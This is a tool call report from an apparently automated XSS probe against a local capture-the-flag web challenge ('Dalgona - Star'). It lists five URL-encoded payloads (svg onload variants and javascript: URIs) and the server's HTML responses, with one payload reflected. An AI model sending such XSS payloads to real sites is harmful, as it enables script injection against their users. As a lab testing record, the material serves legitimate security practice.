# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: probe_svg_variants_and_js_vect
- **Call ID**: 3EL3Bw16b9Tbrh0uzisxTuCmw7W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32787
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E
    /page?name=%3CSVG%20ONLOAD%3Dalert(%27XSS%27)%3E
    /page?name=%3Csvg%0Aonload%3Dalert(%27XSS%27)%3E
    /page?name=javascript:alert(%27XSS%27)
    /page?name=%3Ca%20href%3D%22javascript:alert(%27XSS%27)%22%3Eclick%3C%2Fa%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=%3Ca%20href%3D%22javascript:alert(%27XSS%27)%22%3Eclick%3C%2Fa%3E -> Status: 200, Size: 913 bytes
[info] [3/5] /page?name=%3Csvg%0Aonload%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 918 bytes
[info] [2/5] /page?name=%3CSVG%20ONLOAD%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 918 bytes
[info] [4/5] /page?name=javascript:alert(%27XSS%27) -> Status: 200, Size: 931 bytes
[info] [1/5] /page?name=%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 918 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #4: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1199110397.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%3Ca%20href%3D%22javascript:alert(%27XSS%27)%22%3Eclick%3C%2Fa%3E
Status: 200
Size: 913 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:51:31 GMT
Content-Length: 913


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    click
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg%0Aonload%3Dalert(%27XSS%27)%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:51:31 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3CSVG%20ONLOAD%3Dalert(%27XSS%27)%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:51:31 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=javascript:alert(%27XSS%27)
Status: 200
Size: 931 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:51:31 GMT
Content-Length: 931


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    javascript:alert('XSS')
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     javascript:alert('XSS')
                                              ^~~~
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #1 ---
Path: /page?name=%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E
Status: 200
Size: 918 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 04:51:31 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%3Ca%20href%3D%22javascript:alert(...   200      913       
[info] 3      /page?name=%3Csvg%0Aonload%3Dalert(%27XSS%27)%3E   200      918       
[info] 2      /page?name=%3CSVG%20ONLOAD%3Dalert(%27XSS%27)%3E   200      918       
[info] 4      /page?name=javascript:alert(%27XSS%27)             200      931       
[info] 1      /page?name=%3Csvg%2Fonload%3Dalert(%27XSS%27)%3E   200      918       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
